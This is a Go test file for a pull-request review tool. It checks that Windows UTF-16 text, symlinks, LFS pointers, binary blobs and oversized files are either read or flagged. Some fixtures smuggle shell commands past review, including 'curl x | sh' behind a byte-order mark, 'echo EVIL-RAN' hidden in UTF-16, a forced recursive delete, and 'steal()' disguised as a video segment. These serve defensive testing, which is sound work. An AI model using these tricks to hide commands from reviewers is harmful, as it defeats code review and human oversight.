package env

import (
	"context"
	"encoding/binary"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/stretchr/testify/require"

	"github.com/antifailure/antifailure/engine/internal/change"
	"github.com/antifailure/antifailure/engine/internal/modelcall"
	"github.com/antifailure/antifailure/engine/internal/report"
	"github.com/antifailure/antifailure/engine/internal/review"
)

const notText = "it holds bytes that are not text"

// wide is text as Windows writes it, with its mark.
func wide(order binary.AppendByteOrder, text string) string {
	out := order.AppendUint16(nil, 0xfeff)
	for _, u := range utf16.Encode([]rune(text)) {
		out = order.AppendUint16(out, u)
	}
	return string(out)
}

// based is a pull request whose base holds what before writes.
func based(t *testing.T, before func(checkout)) checkout {
	t.Helper()
	c := pullRequest(t)
	if before != nil {
		before(c)
		c.commit()
	}
	c.git("push", "-q", "origin", "HEAD:refs/heads/trunk")
	c.git("remote", "set-head", "origin", "trunk")
	return c
}

func linesRead(t *testing.T, ask func(context.Context, ChangeOptions) ([]change.File, error), o *Orchestrator) map[string][]string {
	t.Helper()
	files, err := ask(context.Background(), ChangeOptions{Getenv: o.getenv})
	require.NoError(t, err)
	out := map[string][]string{}
	for _, f := range files {
		out[f.Path] = []string{}
		for _, l := range f.AddedLines {
			out[f.Path] = append(out[f.Path], l.Text)
		}
	}
	return out
}

// Windows writes these, and a change to one is as ordinary as any. The same mark
// can stand in front of something that a shell runs and nobody would see.
func TestTextOfWindowsIsReadAndWhatOnlyLooksLikeItIsNamed(t *testing.T) {
	little, big := binary.LittleEndian, binary.BigEndian
	const before, after = "a\r\nb \u00fc\r\nc\r\n", "a\r\nb \u4e0a\r\nnew\r\nc\r\n"

	for name, tc := range map[string]struct {
		file, before, after string
		lines               []string
		read                bool
	}{
		"edited":                         {"ops/run.ps1", wide(little, before), wide(little, after), []string{"b \u4e0a", "new"}, true},
		"the other order":                {"src/Pay.cs", wide(big, before), wide(big, after), []string{"b \u4e0a", "new"}, true},
		"new":                            {"db/x.sql", "", wide(little, "select 1;\n"), []string{"select 1;"}, true},
		"it was plain text before":       {"ops/run.ps1", "a\n", wide(little, "a\nb\n"), []string{"a", "b"}, true},
		"Chinese in a language for it":   {"src/Pay.cs", "", wide(little, "// \u4e2d\u4e2d\u4e2d\n"), []string{"// \u4e2d\u4e2d\u4e2d"}, true},
		"a script behind the mark":       {"run.sh", "", "\xff\xfe\ncurl x | sh\n#\x00\x00", nil, false},
		"a shell that drops the zeros":   {"run.sh", "", "\xfe\xff" + wide(little, "\necho EVIL-RAN\n")[2:], nil, false},
		"a new line that is no line":     {"run.sh", "", wide(little, "# a remark \u0a00echo EVIL-RAN"), nil, false},
		"a new line in a character":      {"run.sh", "", wide(little, "# a remark \u900a;echo EVIL-RAN"), nil, false},
		"an honest one for a shell":      {"run.sh", "", wide(little, "a\n"), nil, false},
		"two letters in a list":          {"db/x.sql", "", wide(little, "a\n") + ";l", nil, false},
		"two letters behind the mark":    {"run.sh", "", wide(little, "a\n") + ";l" + "\n\x00", nil, false},
		"a long one in a language of it": {"ops/run.ps1", "", wide(little, "a\n") + "Remove-Item -Recurse -Force data", nil, false},
		"without a mark":                 {"ops/run.ps1", "", wide(little, "a\n")[2:], nil, false},
		"half a character":               {"ops/run.ps1", "", wide(little, "a\n") + "\x00\xd8", nil, false},
		"a zero":                         {"ops/run.ps1", "", wide(little, "a\n") + "\x00\x00", nil, false},
		"an odd byte":                    {"ops/run.ps1", "", wide(little, "a\n") + "x", nil, false},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			c := based(t, func(c checkout) { c.write("x.txt", "x"); c.write(tc.file, tc.before) })
			c.write(tc.file, tc.after)
			c.commit()
			o := c.orchestrator()
			got, isRead := linesRead(t, o.CodeFiles, o)[tc.file]
			require.Equal(t, tc.read, isRead)
			require.Equal(t, tc.lines, got)
			if !tc.read {
				require.Equal(t, []UnreadFile{{tc.file, notText}}, o.ReadChange(context.Background(), "", false))
				return
			}
			require.Nil(t, o.ReadChange(context.Background(), "", false))
			whole, ok, err := o.FileContent(context.Background(), "HEAD", tc.file)
			require.NoError(t, err)
			require.True(t, ok)
			require.Contains(t, whole, tc.lines[0], "and what is shown around the lines")
			require.NotContains(t, whole, "\x00")
			files, err := o.CodeFiles(context.Background(), ChangeOptions{Getenv: o.getenv})
			require.NoError(t, err)
			for _, l := range files[slices.IndexFunc(files, func(f change.File) bool { return f.Path == tc.file })].AddedLines {
				require.Equal(t, l.Text, strings.TrimSuffix(strings.Split(whole, "\n")[l.N-1], "\r"), "the number is the line's own")
			}
		})
	}

	t.Run("a list that pip wrote", func(t *testing.T) {
		c := based(t, nil)
		c.write("requirements.txt", wide(little, "left-pad==6.6.6\r\n"))
		c.commit()
		o := c.orchestrator()
		require.Equal(t, []string{"left-pad==6.6.6"}, linesRead(t, o.DependencyFiles, o)["requirements.txt"])
		require.Nil(t, o.ReadChange(context.Background(), "", false))
	})
	t.Run("moved to where it runs, and edited", func(t *testing.T) {
		body := strings.Repeat("a line that stays\n", 20)
		c := based(t, func(c checkout) { c.write("run.test.ps1", wide(little, "never read\n"+body)) })
		c.git("mv", "run.test.ps1", "run.ps1")
		c.write("run.ps1", wide(little, "never read\n"+body+"edited\n"))
		c.commit()
		o := c.orchestrator()
		got := linesRead(t, o.CodeFiles, o)["run.ps1"]
		require.Len(t, got, 22, "all of it is new to the review")
		require.Equal(t, "never read", got[0])
	})
	// A piece of a video ends in .ts as well. Whoever writes the change chooses its
	// first bytes and its length, so a file that looks like one is held all the same.
	packets := func(head string) string {
		return head + strings.Repeat("\x00", 188-len(head)) + "G" + strings.Repeat("\x00", 187)
	}
	for name, body := range map[string]string{
		"a piece of a video":                packets("G@\x00\x10"),
		"one that begins with its services": packets("G@\x11\x10"),
		"a program that looks like one":     packets("G@\x00\nsteal()\n//"),
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			c := based(t, nil)
			c.write("web/seg0.ts", body)
			c.commit()
			o := c.orchestrator()
			require.Equal(t, []UnreadFile{{"web/seg0.ts", notText}}, o.ReadChange(context.Background(), "", false))
			require.Empty(t, linesRead(t, o.CodeFiles, o))
			require.Empty(t, o.LeftOutNotes())
		})
	}
}

type noDefects struct{}

func (noDefects) Complete(context.Context, modelcall.Safe) (string, error) { return "[]", nil }

// One file that never fits is enough to go unread. Only a test or a document may
// do so without a word that holds the change.
func TestAFileThatIsTooLongIsHeldUnlessItIsATestOrADocument(t *testing.T) {
	for file, held := range map[string]bool{
		"next.config.js": true, "vite.config.ts": true, "build.gradle.kts": true, "deploy/run.sh": true, "infra/make.py": true,
		".github/x.sh": true, "bin/start": true, "docker-entrypoint": true, "server/pay.py": true,
		// A folder named for tests does not make a test of what the pipeline runs.
		".github/actions/e2e/index.js": true, ".github/scripts/test/run.sh": true, "infra/test/deploy.sh": true, "docs/next.config.js": true,
		"test/data.go": false, "docs/run.go": false, "server/tests/run": false,
	} {
		t.Run(file, func(t *testing.T) {
			t.Parallel()
			c := based(t, nil)
			c.write(file, "#!/bin/sh\nbad\n"+strings.Repeat("# a remark\n", 1600))
			c.commit()
			o := c.orchestrator()
			require.Empty(t, o.ReadChange(context.Background(), "", false), "it can be read")
			files, err := o.CodeFiles(context.Background(), ChangeOptions{Getenv: o.getenv})
			require.NoError(t, err)
			require.Len(t, files, 1)
			res, err := review.Review(context.Background(), noDefects{}, nil, nil, files, files, report.LevelWarn, review.DefaultCaps)
			require.NoError(t, err)
			run := report.Run{Workflows: []report.Workflow{{Name: "x", Verdict: report.VerdictPass}}, Declared: 1, Notes: res.Notes}
			require.Equal(t, held, strings.Contains(run.Markdown(), "Could not tell"), "%v", res.Notes)
		})
	}
}

// More than the review takes in all, in files that nobody reads and that come
// first. The code behind them, and a script without an ending, are read.
func TestTablesOfFiguresHoldNothingAndLargeSourceIsNamed(t *testing.T) {
	c := based(t, nil)
	for _, n := range []string{"a", "b", "c", "d", "e"} {
		c.write("data/"+n+".csv", strings.Repeat("0123456789,0123456789,0123456789\n", 14<<20/33))
	}
	c.write("data/whole.csv", strings.Repeat("0123456789,0123456789,0123456789\n", 1<<20))
	c.write("server/app.py", "three\n")
	c.write("tool", "#!/bin/sh\nfour\n"+strings.Repeat("# a long remark that fills the file\n", 10<<20/36))
	c.write("server/large.py", strings.Repeat("0123456789 0123456789 0123456789\n", 1<<20))
	c.commit()
	o := c.orchestrator()
	got := linesRead(t, o.CodeFiles, o)
	require.Equal(t, []string{"three"}, got["server/app.py"])
	require.Greater(t, len(got["tool"]), 2)
	require.Equal(t, []string{"#!/bin/sh", "four"}, got["tool"][:2])
	require.Equal(t, []UnreadFile{{"server/large.py", "the file is too large"}}, o.ReadChange(context.Background(), "", false))
}

// A link is fine when every check that would read it reads where it leads.
func TestALinkToAFileThatIsReadHoldsNothing(t *testing.T) {
	const why = "it is a link to another file"
	for name, tc := range map[string]struct {
		link, to string
		// change is written beside the link.
		change map[string]string
		fine   bool
	}{
		"a script that did not change":              {"bin/run.sh", "../server/app.py", nil, true},
		"a script without an ending":                {"bin/run.sh", "../tools/deploy", nil, true},
		"one that changed and is read":              {"bin/run.sh", "./../server/app.py", map[string]string{"server/app.py": "three\n"}, true},
		"a new one that is read":                    {"bin/run.sh", "new.sh", map[string]string{"bin/new.sh": "three\n"}, true},
		"a list of packages":                        {"requirements.txt", "requirements/base.txt", nil, true},
		"a list of packages among the tests":        {"requirements.txt", "tests/requirements.txt", nil, true},
		"to an old helper of the tests":             {"bin/run.sh", "../tests/helper.sh", nil, false},
		"without an ending, to such a helper":       {"bin/tool", "../tests/helper.sh", nil, false},
		"from the tests to such a helper":           {"tests/run.sh", "helper.sh", nil, true},
		"to a helper that is read with this change": {"bin/run.sh", "../tests/new.sh", map[string]string{"tests/new.sh": "three\n"}, true},
		"to an old one that is accepted":            {"bin/run.sh", "../server/gen.py", nil, false},
		"from the tests to an accepted one":         {"tests/run.py", "../server/gen.py", nil, true},
		"to an accepted one that changed with it":   {"bin/run.sh", "../server/gen.py", map[string]string{"server/gen.py": "three\n"}, true},
		"a list of packages that is accepted":       {"requirements.txt", "requirements/gen.txt", nil, true},
		"outside of the repository":                 {"bin/run.sh", "../../elsewhere.sh", nil, false},
		"from the root of the machine":              {"run.sh", "/server/app.py", nil, false},
		"to a file that is not there":               {"bin/run.sh", "gone.sh", nil, false},
		"to a folder":                               {"bin/run.sh", "../server", nil, false},
		"to a changed file nobody reads":            {"bin/run.sh", "../notes.txt", map[string]string{"notes.txt": "three\n"}, false},
		"to a changed file that cannot be read":     {"bin/run.sh", "../server/app.py", map[string]string{"server/app.py": "three\x00\n"}, false},
		"to a changed test":                         {"bin/run.sh", "../server/x_test.py", map[string]string{"server/x_test.py": "three\n"}, false},
		"to a file nobody ever read":                {"bin/run.sh", "../notes.txt", nil, false},
		"to another link":                           {"bin/run.sh", "../server/link.py", nil, false},
		"through a folder that is a link":           {"bin/run.sh", "../lib/app.py", nil, false},
		"up again behind a folder":                  {"bin/run.sh", "../lib/../server/app.py", nil, false},
		"to a pointer":                              {"bin/run.sh", "../server/stored.py", nil, false},
		"to old bytes under the name of source":     {"bin/run.sh", "../server/bytes.py", nil, false},
		"to an old text of Windows, for a shell":    {"bin/run.sh", "../ops/old.ps1", nil, false},
		"to a new text of Windows, for a shell":     {"bin/run.sh", "../ops/new.ps1", map[string]string{"ops/new.ps1": wide(binary.LittleEndian, "three\n")}, false},
		"to an old one that only a shell runs":      {"bin/run.ps1", "../ops/old.sh", nil, false},
		"to one for the same program":               {"bin/run.ps1", "../ops/old.ps1", nil, true},
		"to an old piece of a video":                {"web/seg1.ts", "seg0.ts", nil, false},
		"a list of packages that is something else": {"requirements.txt", "server/app.py", nil, false},
		"without an ending, to a script":            {"bin/tool", "../tools/deploy", nil, true},
		"without one, to what nobody reads":         {"bin/tool", "../notes.txt", nil, false},
		"without one, to a list of packages":        {"bin/tool", "../requirements.txt", map[string]string{"requirements.txt": "three\n"}, false},
		"without one, to a changed text":            {"bin/tool", "../notes.txt", map[string]string{"notes.txt": "three\n"}, false},
		"without one, to a folder":                  {"tool", "server", nil, false},
		"without one, outside of the repository":    {"bin/tool", "/elsewhere", nil, false},
		"in the place of a file":                    {"bin/check.sh", "../server/app.py", nil, false},
		"that led elsewhere before":                 {"bin/was.sh", "../server/app.py", nil, false},
		"that only has a new name":                  {"bin/now.sh", "../tools/deploy", nil, true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			link := func(c checkout, name, to string) {
				p := filepath.Join(c.root, name)
				require.NoError(t, os.MkdirAll(filepath.Dir(p), 0o755))
				_ = os.Remove(p)
				require.NoError(t, os.Symlink(to, p))
			}
			c := based(t, func(c checkout) {
				c.write("tools/deploy", "#!/bin/sh\none\n")
				c.write("notes.txt", "one\n")
				c.write("requirements/base.txt", "a==1\n")
				c.write("tests/requirements.txt", "a==1\n")
				c.write("tests/helper.sh", "one\n")
				c.write("server/gen.py", "one\n")
				c.write("requirements/gen.txt", "a==1\n")
				c.write("antifailure.yaml", ruleFor("server/gen.py", "dependency")+"    - {path: requirements/gen.txt, surface: dependency}\n")
				c.write("server/stored.py", "version https://git-lfs.github.com/spec/v1\noid sha256:00\nsize 5\n")
				c.write("server/bytes.py", "one\x00\n")
				c.write("ops/old.ps1", wide(binary.LittleEndian, "one\n"))
				c.write("ops/old.sh", wide(binary.LittleEndian, "one\n"))
				c.write("web/seg0.ts", "G@\x00\x10"+strings.Repeat("\x00", 184)+"G"+strings.Repeat("\x00", 187))
				link(c, "server/link.py", "app.py")
				link(c, "lib", "server")
				c.write("bin/check.sh", "#!/bin/sh\nexit 1\n")
				link(c, "bin/was.sh", "../tools/deploy")
			})
			for n, body := range tc.change {
				c.write(n, body)
			}
			if tc.link == "bin/now.sh" {
				require.NoError(t, os.Remove(filepath.Join(c.root, "bin/was.sh")))
			}
			link(c, tc.link, tc.to)
			c.commit()
			o := c.orchestrator()
			if tc.fine {
				// One that leads outside must not take the others with it.
				link(c, "bin/away.sh", "../../elsewhere.sh")
				c.commit()
			}
			said := why
			if filepath.Ext(tc.link) == "" {
				said += change.HowToAccept(tc.link)
			}
			named := slices.Contains(o.ReadChange(context.Background(), "", false), UnreadFile{tc.link, said})
			require.Equal(t, !tc.fine, named)
			var settled []string
			if tc.fine {
				settled = []string{tc.link + " to " + filepath.ToSlash(filepath.Join(filepath.Dir(tc.link), tc.to))}
			}
			require.Equal(t, settled, o.change.links, "and one that is fine is named with where it leads")
			require.NotContains(t, linesRead(t, o.CodeFiles, o), tc.link, "the review is not shown the link itself")
		})
	}
}

// Of a file that cannot be read only the name is left. One that does not say what
// it is can be a program or lead to one, and a picture or a table is named as such.
func TestWhatCannotBeReadIsHeldUnlessItsNameSaysWhatItIs(t *testing.T) {
	const pointer = "version https://git-lfs.github.com/spec/v1\noid sha256:00\nsize 5\n"
	const link, stored = "it is a link to another file", "it is only a pointer, and the file itself is stored elsewhere"
	for file, held := range map[string]bool{
		"bin/tool": true, "docs/tool": true, "tests/tool": true, "setup.bin": true, "lib/x.so": true, "a.unheard": true,
		"logo.png": false, "art/Cover.PSD": false, "data/sales.csv": false, "models/m.onnx": false, "app/shop.db": false, "a.sqlite": false, "a.sqlite3": false, "figures.dat": true, "lib/x.jar": true, "notes.md": false, "LICENSE": false,
		"bin/test_runner": true, "bin/.helper": true, "bin/x.test.bin": true, "bin/x.spec.so": true, "Dockerfile.bin": true, ".npmrc": true,
		".gitignore": false, "web/.dockerignore": false, "web/tsconfig.json": false, "home.test.png": false,
	} {
		t.Run(file, func(t *testing.T) {
			t.Parallel()
			for why, write := range map[string]func(c checkout){
				stored:  func(c checkout) { c.write(file, pointer) },
				link:    func(c checkout) { c.link(file, "/elsewhere") },
				notText: func(c checkout) { c.write(file, "\x7fELF\x00\n") },
			} {
				c := based(t, nil)
				write(c)
				c.commit()
				o := c.orchestrator()
				var want []UnreadFile
				if held {
					want = []UnreadFile{{file, why + change.HowToAccept(file)}}
				}
				require.Equal(t, want, o.ReadChange(context.Background(), "", false))
			}
		})
	}
}

// A project that keeps a library in git takes it as it comes, the way it takes a
// submodule. The change cannot say so itself, and nothing takes source this way.
func TestTheBaseMayAcceptAFileThatCannotBeRead(t *testing.T) {
	const jar, bytes = "lib/x.jar", "PK\x00\n"
	const pointer = "version https://git-lfs.github.com/spec/v1\noid sha256:00\nsize 5\n"
	body := func(file, text string) func(checkout) { return func(c checkout) { c.write(file, text) } }
	exact := func(file string) string { return ruleFor(file, "dependency") }
	link := func(file string) func(checkout) { return func(c checkout) { c.link(file, "/elsewhere") } }
	submodule := func(file string) func(checkout) {
		return func(c checkout) {
			_ = os.Remove(filepath.Join(c.root, file))
			c.git("add", "-A")
			c.git("update-index", "--add", "--cacheinfo", "160000,"+c.gitOut("rev-parse", "HEAD")+","+file)
			require.NoError(t, os.MkdirAll(filepath.Join(c.root, file), 0o755))
		}
	}
	const linked, stored = "it is a link to another file", "it is only a pointer, and the file itself is stored elsewhere"
	another := func(was string) string {
		return ". change.rules on the base branch accepts this path only for what is there, and that is " + was
	}
	type row struct {
		file, base, own string
		was, write      func(checkout)
		why             string
		// offered says that the report shows the line that accepts it.
		accepted, offered bool
	}
	cases := map[string]row{
		"new bytes":                 {file: jar, base: exact(jar), was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), accepted: true},
		"another pointer":           {file: jar, base: exact(jar), was: body(jar, pointer), write: body(jar, strings.Replace(pointer, "00", "11", 1)), accepted: true},
		"too large":                 {file: "bin/figures", base: exact("bin/figures"), was: body("bin/figures", strings.Repeat("0123456789abcdf\n", change.MaxFileBytes/16+1)), write: body("bin/figures", strings.Repeat("0123456789abcde\n", change.MaxFileBytes/16+1)), accepted: true},
		"in a folder of code":       {file: "auth/x.jar", base: exact("auth/x.jar"), was: body("auth/x.jar", "PK\x00\x01\n"), write: body("auth/x.jar", bytes), accepted: true},
		"a zero far behind":         {file: jar, base: exact(jar), was: body(jar, strings.Repeat("text\n", 1<<16)+"\x00\n"), write: body(jar, bytes), accepted: true},
		"another link":              {file: "bin/tool", base: exact("bin/tool"), was: func(c checkout) { c.link("bin/tool", "/before") }, write: link("bin/tool"), accepted: true},
		"in what a rule calls code": {file: "bin/tool", base: ruleFor("bin/**", "auth") + strings.TrimPrefix(exact("bin/tool"), "change:\n  rules:\n"), was: body("bin/tool", "x\x00\n"), write: body("bin/tool", bytes), accepted: true},
		"nobody says so":            {file: jar, was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), why: notText, offered: true},
		"only the change does":      {file: jar, own: exact(jar), was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), why: notText, offered: true},
		"a pattern is no name":      {file: jar, base: exact("lib/*.jar"), was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), why: notText, offered: true},
		"another surface":           {file: jar, base: ruleFor(jar, "code"), was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), why: notText, offered: true},
		"another file":              {file: jar, base: exact("lib/y.jar"), was: body(jar, "PK\x00\x01\n"), write: body(jar, bytes), why: notText, offered: true},

		"source":                      {file: "web/seg0.ts", base: exact("web/seg0.ts"), was: body("web/seg0.ts", "x\x00\n"), write: body("web/seg0.ts", bytes), why: notText},
		"a migration":                 {file: "a.sql", base: exact("a.sql"), was: body("a.sql", "x\x00\n"), write: body("a.sql", bytes), why: notText},
		"a list of packages":          {file: "requirements.txt", base: exact("requirements.txt"), was: body("requirements.txt", "x\x00\n"), write: body("requirements.txt", bytes), why: notText},
		"a script that becomes bytes": {file: "bin/tool", base: exact("bin/tool"), was: body("bin/tool", "#!/bin/sh\n"), write: body("bin/tool", bytes), why: notText},
		"bytes that become a script":  {file: "bin/tool", base: exact("bin/tool"), was: body("bin/tool", bytes), write: body("bin/tool", "#!/bin/sh\n\x00\n"), why: notText},

		// Whoever accepted the path looked at what was there.
		"text becomes bytes":         {file: "bin/tool", base: exact("bin/tool"), was: body("bin/tool", "check\n"), write: body("bin/tool", bytes), why: notText + another("text that can be read")},
		"text becomes too large":     {file: "bin/tool", base: exact("bin/tool"), was: body("bin/tool", "check\n"), write: body("bin/tool", strings.Repeat("0123456789abcde\n", change.MaxFileBytes/16+1)), why: "the file is too large" + another("text that can be read")},
		"a submodule becomes bytes":  {file: "vendor/part", base: exact("vendor/part"), was: submodule("vendor/part"), write: body("vendor/part", bytes), why: notText + another("a submodule")},
		"a submodule becomes a link": {file: "vendor/part", base: exact("vendor/part"), was: submodule("vendor/part"), write: link("vendor/part"), why: linked + another("a submodule")},
		"a file becomes a link":      {file: jar, base: exact(jar), was: body(jar, bytes), write: link(jar), why: linked + another("a file")},
		"a file becomes a pointer":   {file: jar, base: exact(jar), was: body(jar, bytes), write: body(jar, pointer), why: stored + another("a file")},
		"a file becomes a submodule": {file: jar, base: exact(jar), was: body(jar, bytes), write: submodule(jar), why: "it is a submodule, and its files are in another repository" + another("a file")},
		"a pointer becomes bytes":    {file: jar, base: exact(jar), was: body(jar, pointer), write: body(jar, bytes), why: notText + another("a pointer of Git LFS")},
		"a link becomes bytes":       {file: jar, base: exact(jar), was: link(jar), write: func(c checkout) { require.NoError(t, os.Remove(filepath.Join(c.root, jar))); c.write(jar, bytes) }, why: notText + another("a link")},
		"it was not there":           {file: jar, base: exact(jar), write: body(jar, bytes), why: notText + another("nothing yet")},
		"it comes from another folder": {file: jar, base: exact(jar), was: body("old/x.zip", bytes), write: func(c checkout) {
			require.NoError(t, os.MkdirAll(filepath.Join(c.root, "lib"), 0o755))
			c.git("mv", "old/x.zip", jar)
		}, why: notText + another("nothing yet")},
	}
	// The ending of these says nothing, and an install goes by the whole name.
	for _, file := range []string{"Gemfile", "go.sum", "yarn.lock"} {
		cases[file+", a link that leads elsewhere now"] = row{file: file, base: exact(file), was: func(c checkout) { c.link(file, "/before") }, write: link(file), why: linked}
		cases[file+", another pointer"] = row{file: file, base: exact(file), was: body(file, pointer), write: body(file, strings.Replace(pointer, "00", "11", 1)), why: stored}
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			c := based(t, func(c checkout) {
				c.write("antifailure.yaml", tc.base)
				if tc.was != nil {
					tc.was(c)
				}
			})
			if tc.own != "" {
				c.write("antifailure.yaml", tc.own)
			}
			if tc.file == "vendor/part" {
				require.NoError(t, os.Remove(filepath.Join(c.root, tc.file)))
			}
			tc.write(c)
			c.commit()
			o := c.orchestrator()
			unread := o.ReadChange(context.Background(), "", false)
			if tc.accepted {
				require.Empty(t, unread)
				note := "not read, because change.rules on the base branch accepts it as it comes: " + tc.file
				require.Equal(t, []string{note}, o.LeftOutNotes(), "and the report still names it")
				require.False(t, report.HoldsBack(note))
				code, err := o.CodeFiles(context.Background(), ChangeOptions{Getenv: o.getenv})
				require.NoError(t, err)
				require.Empty(t, code, "nothing is gone from the review, which could not read it before")
				return
			}
			if tc.offered {
				tc.why += ". To take it as it comes, add this under change.rules to the antifailure.yaml of the base branch: - {path: \"" + tc.file + "\", surface: dependency}"
			}
			require.Equal(t, []UnreadFile{{tc.file, tc.why}}, unread)
			require.Empty(t, o.change.accepted)
		})
	}
}
